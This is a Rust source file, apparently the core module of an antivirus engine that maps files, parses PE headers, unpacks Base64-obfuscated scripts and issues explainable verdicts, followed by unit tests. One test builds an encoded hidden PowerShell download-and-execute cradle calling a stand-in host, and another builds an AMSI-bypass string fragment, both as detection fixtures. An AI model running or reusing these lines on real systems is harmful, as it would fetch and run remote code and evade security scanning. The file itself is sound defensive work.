//! # VanguardAV Engine
//!
//! Ultra-fast, zero-copy static analysis engine with an explainable
//! 4-profile "True-Cause" verdict matrix.
//!
//! Pipeline:
//! 1. `memmap2` zero-copy mapping ([`scan_file`]) or direct slice ([`scan_bytes`])
//! 2. Blake3 content hashing
//! 3. Zero-copy PE32/PE64 deconstruction (headers, Authenticode, Rich Header,
//!    section entropy, IAT) — [`pe`]
//! 4. Script / macro unpacking with recursive Base64 decoding — [`script`]
//! 5. SIMD multi-pattern behavioral matching — [`signatures`]
//! 6. 4-profile verdict matrix with plain-English explanations — [`matrix`]

pub mod error;
pub mod matrix;
pub mod pe;
pub mod report;
pub mod script;
pub mod signatures;
pub mod sim;

use crate::error::{EngineError, Result};
use crate::matrix::EvalInput;
use crate::report::{FileFormat, ScanReport, ThreatVerdict};
use crate::script::{detect_script_type, unpack_script};
use crate::signatures::{extract_indicators, derive_behaviors, behavior_label, Behavior, PatternMatcher};
use memmap2::MmapOptions;
use std::collections::BTreeSet;
use std::fs::File;
use std::path::{Path, PathBuf};
use std::time::Instant;

/// Analyze an in-memory byte slice. `path` is optional context (used for
/// script-type detection and recorded in the report).
///
/// Never performs file I/O itself, so it is also the entry point used by
/// `vanguard test-verdicts` for simulated payloads.
pub fn scan_bytes(path: Option<PathBuf>, bytes: &[u8]) -> ScanReport {
    let started = Instant::now();

    let blake3_hash = blake3::hash(bytes).to_hex().to_string();

    let matcher = PatternMatcher::global();
    let mut eicar = matcher.find_eicar(bytes);

    // --- PE deconstruction (zero-copy) -----------------------------------
    let pe_dec = if crate::pe::looks_like_pe(bytes) {
        crate::pe::analyze_pe(bytes)
    } else {
        None
    };

    // --- Script unpacking (Base64 / obfuscation) -------------------------
    let script_label = detect_script_type(path.as_deref(), bytes);
    let mut script_metadata = None;
    let mut unpacked_payload: Option<Vec<u8>> = None;
    if let Some(label) = script_label {
        let unpacked = unpack_script(label, bytes);
        script_metadata = Some(unpacked.metadata);
        if !unpacked.unpacked_payload.is_empty() {
            unpacked_payload = Some(unpacked.unpacked_payload);
        }
    }

    // --- SIMD multi-pattern behavioral match ------------------------------
    let mut behaviors: BTreeSet<Behavior> = BTreeSet::new();
    matcher.match_all(bytes, &mut behaviors);
    if let Some(payload) = &unpacked_payload {
        matcher.match_all(payload, &mut behaviors);
        if matcher.find_eicar(payload) {
            eicar = true;
        }
    }
    if eicar {
        behaviors.insert(Behavior::EicarTestString);
    }

    // Co-occurrence derivation (injection = thread + alloc/write, ...)
    derive_behaviors(&mut behaviors);

    // --- Network / infrastructure indicators ------------------------------
    let mut indicators = signatures::NetworkIndicators::default();
    extract_indicators(bytes, &mut indicators);
    if let Some(payload) = &unpacked_payload {
        extract_indicators(payload, &mut indicators);
    }

    // --- Verdict matrix ---------------------------------------------------
    let file_format = match (&pe_dec, script_label) {
        (Some(d), _) => {
            if d.metadata.is_64bit {
                FileFormat::Pe64
            } else {
                FileFormat::Pe32
            }
        }
        (None, Some(label)) => FileFormat::Script(label.to_string()),
        (None, None) => FileFormat::RawBinary,
    };

    let eval = EvalInput {
        behaviors: &behaviors,
        urls: &indicators.urls,
        ips: &indicators.ips,
        onions: &indicators.onions,
        pe: pe_dec.as_ref().map(|d| &d.metadata),
        script: script_metadata.as_ref(),
        eicar,
    };
    let output = crate::matrix::evaluate(&eval);

    // --- Plain-English behavior list --------------------------------------
    let mut detected_behaviors: Vec<String> = behaviors
        .iter()
        .filter(|b| !b.is_marker())
        .map(|b| behavior_label(*b).to_string())
        .collect();
    if let Some(d) = &pe_dec {
        detected_behaviors.extend(d.iat_behaviors.iter().cloned());
    }
    if let Some(sm) = &script_metadata {
        if sm.decoded_base64_layers > 0 {
            detected_behaviors.push(format!(
                "Decoded {} Base64-encoded PowerShell/JScript payload layer(s)",
                sm.decoded_base64_layers
            ));
        }
        if sm.deobfuscated_fragments > 0 {
            detected_behaviors.push(format!(
                "Collapsed {} obfuscated string-concatenation / escape fragment(s)",
                sm.deobfuscated_fragments
            ));
        }
    }
    // Stable de-duplication preserving insertion order
    {
        let mut seen = BTreeSet::new();
        detected_behaviors.retain(|s| seen.insert(s.clone()));
    }

    let mut network_indicators: Vec<String> = Vec::new();
    network_indicators.extend(indicators.urls.iter().cloned());
    network_indicators.extend(indicators.ips.iter().cloned());
    network_indicators.extend(indicators.onions.iter().cloned());

    ScanReport {
        target_path: path,
        file_size: bytes.len() as u64,
        blake3_hash,
        file_format,
        verdict: output.verdict,
        exact_cause_summary: output.exact_cause_summary,
        detected_behaviors,
        matched_profiles: output.matched_profiles,
        network_indicators,
        pe_metadata: pe_dec.map(|d| d.metadata),
        script_metadata,
        scan_duration_microseconds: started.elapsed().as_micros() as u64,
        served_from_cache: false,
    }
}

/// Memory-map and analyze a file on disk (zero-copy).
pub fn scan_file(path: &Path) -> Result<ScanReport> {
    let meta = std::fs::metadata(path).map_err(|e| EngineError::Io {
        path: path.to_path_buf(),
        source: e,
    })?;
    if meta.is_dir() {
        return Err(EngineError::NotRegularFile(path.to_path_buf()));
    }

    // Empty files cannot be memory-mapped on all platforms — scan directly.
    if meta.len() == 0 {
        return Ok(scan_bytes(Some(path.to_path_buf()), b""));
    }

    let file = File::open(path).map_err(|e| EngineError::Io {
        path: path.to_path_buf(),
        source: e,
    })?;
    // SAFETY: the map is read-only and only borrowed for the duration of this
    // function; concurrent external modification degrades gracefully to a torn
    // read (scan still completes, verdict still explainable).
    let map = unsafe { MmapOptions::new().map(&file) }.map_err(|e| EngineError::MemoryMap {
        path: path.to_path_buf(),
        source: e,
    })?;
    Ok(scan_bytes(Some(path.to_path_buf()), &map))
}

/// Convenience: worst verdict of a set (used for exit codes / summary rows).
pub fn worst_verdict<'a>(reports: impl IntoIterator<Item = &'a ScanReport>) -> Option<ThreatVerdict> {
    use ThreatVerdict::*;
    let mut worst: Option<ThreatVerdict> = None;
    for r in reports {
        let rank = |v: ThreatVerdict| match v {
            MaliciousThreat => 5,
            SuspiciousPacked => 4,
            NoticeUnlicensedApp => 3,
            NoticeSystemOptimizer => 2,
            CleanOpenSource => 1,
            Clean => 0,
        };
        let better = match worst {
            None => true,
            Some(w) => rank(r.verdict) > rank(w),
        };
        if better {
            worst = Some(r.verdict);
        }
    }
    worst
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::report::ThreatVerdict;

    #[test]
    fn open_source_binary_is_clean_opensource() {
        let bytes = sim::sim_open_source_binary();
        let report = scan_bytes(None, &bytes);
        assert_eq!(report.verdict, ThreatVerdict::CleanOpenSource, "{}", report.exact_cause_summary);
        assert!(report.pe_metadata.as_ref().unwrap().is_64bit);
        assert!(!report.pe_metadata.unwrap().authenticode_signed);
    }

    #[test]
    fn unlicensed_patcher_is_notice_not_virus() {
        let bytes = sim::sim_unlicensed_patcher();
        let report = scan_bytes(Some(PathBuf::from("activator.bat")), &bytes);
        assert_eq!(report.verdict, ThreatVerdict::NoticeUnlicensedApp, "{}", report.exact_cause_summary);
        assert!(report.exact_cause_summary.contains("NO data theft"));
    }

    #[test]
    fn optimizer_is_notice_not_virus() {
        let bytes = sim::sim_registry_optimizer();
        let report = scan_bytes(Some(PathBuf::from("tweak.ps1")), &bytes);
        assert_eq!(report.verdict, ThreatVerdict::NoticeSystemOptimizer, "{}", report.exact_cause_summary);
        assert!(report.exact_cause_summary.contains("No malicious behavior"));
    }

    #[test]
    fn trojanized_crack_is_malicious_threat() {
        let bytes = sim::sim_trojanized_crack();
        let report = scan_bytes(Some(PathBuf::from("game_crack.bat")), &bytes);
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat, "{}", report.exact_cause_summary);
        assert!(report.exact_cause_summary.starts_with("CRITICAL THREAT"));
        assert!(report.exact_cause_summary.contains("licensing"));
    }

    #[test]
    fn eicar_is_detected() {
        let report = scan_bytes(None, &sim::sim_eicar());
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat);
        assert!(report.exact_cause_summary.contains("EICAR"));
        assert!(report.detected_behaviors.iter().any(|b| b.contains("EICAR")));
    }

    #[test]
    fn ransomware_is_malicious() {
        let report = scan_bytes(Some(PathBuf::from("encrypt.ps1")), &sim::sim_ransomware());
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat, "{}", report.exact_cause_summary);
        assert!(report.exact_cause_summary.contains("Shadow Copy") || report.exact_cause_summary.contains("encrypt"));
    }

    #[test]
    fn cryptominer_is_malicious() {
        let report = scan_bytes(Some(PathBuf::from("mine.bat")), &sim::sim_cryptominer());
        assert_eq!(report.verdict, ThreatVerdict::MaliciousThreat, "{}", report.exact_cause_summary);
        assert!(report.exact_cause_summary.contains("mining pool"));
    }

    #[test]
    fn benign_text_is_clean() {
        let report = scan_bytes(None, &sim::sim_benign_text());
        assert_eq!(report.verdict, ThreatVerdict::Clean, "{}", report.exact_cause_summary);
    }

    #[test]
    fn base64_powershell_payload_is_unpacked() {
        // PowerShell -EncodedCommand of: "Invoke-Expression $env:TEMP\payload.ps1"
        let inner = "IEX (New-Object Net.WebClient).DownloadString('http://bad.example/x')";
        let utf16: Vec<u8> = inner
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        use base64::Engine;
        let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16);
        let script = format!("powershell.exe -NoP -NonI -W Hidden -Enc {b64}\n").into_bytes();
        let report = scan_bytes(Some(PathBuf::from("drop.ps1")), &script);
        assert!(report.script_metadata.as_ref().unwrap().decoded_base64_layers >= 1);
        // The decoded payload contains a URL + WebClient exfil primitive
        assert!(!report.network_indicators.is_empty(), "URL should surface after Base64 decode");
    }

    #[test]
    fn string_concat_deobfuscation() {
        let script = b"$a = 'Amsi' + 'ScanBuffer'; $b = 'VirtualProtect'; echo done";
        let report = scan_bytes(Some(PathBuf::from("x.ps1")), script);
        // After collapsing 'Amsi'+'ScanBuffer' the AMSI marker must be visible,
        // and with VirtualProtect present the derived bypass behavior fires.
        assert!(report
            .matched_profiles
            .iter()
            .any(|p| matches!(p, crate::report::BehavioralProfile::MaliciousThreat(_)))
            || report.detected_behaviors.iter().any(|d| d.contains("AMSI")),
            "AMSI co-occurrence should fire after deobfuscation: {:?}",
            report.detected_behaviors
        );
    }
}
